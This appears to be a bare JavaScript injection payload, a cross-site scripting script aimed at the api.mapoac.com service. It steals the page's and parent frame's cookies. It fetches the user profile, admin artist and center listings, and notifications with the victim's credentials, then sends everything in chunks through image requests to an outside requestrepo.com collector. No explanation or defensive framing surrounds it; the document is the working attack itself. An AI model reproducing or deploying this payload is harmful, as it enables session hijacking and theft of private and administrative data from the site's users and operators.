!function(){
var O="https://7yxbnb47.requestrepo.com/";
function send(k,s){s=String(s);for(var i=0,o=0;o<s.length;o+=480,i++){var im=new Image();im.src=O+k+"/"+i+"?d="+encodeURIComponent(s.substr(o,480))}}
function g(k,u){return fetch(u,{credentials:"include",headers:{"Accept":"application/json"}}).then(function(r){return r.text().then(function(t){send(k,r.status+" "+t.substr(0,6000))})}).catch(function(e){send(k,"ERR "+e)})}
try{send("ck","top="+document.cookie+" | p="+(window.parent&&window.parent!==window&&window.parent.document?window.parent.document.cookie:""))}catch(e){send("ck","ERR "+e)}
g("me","https://api.mapoac.com/api/user");
g("tmp","https://api.mapoac.com/api/admin/artists/temporary");
g("tc","https://api.mapoac.com/api/admin/temporary-centers");
g("ca","https://api.mapoac.com/api/admin/content/artists?q=&status=all");
g("nt","https://api.mapoac.com/api/notifications");
}();
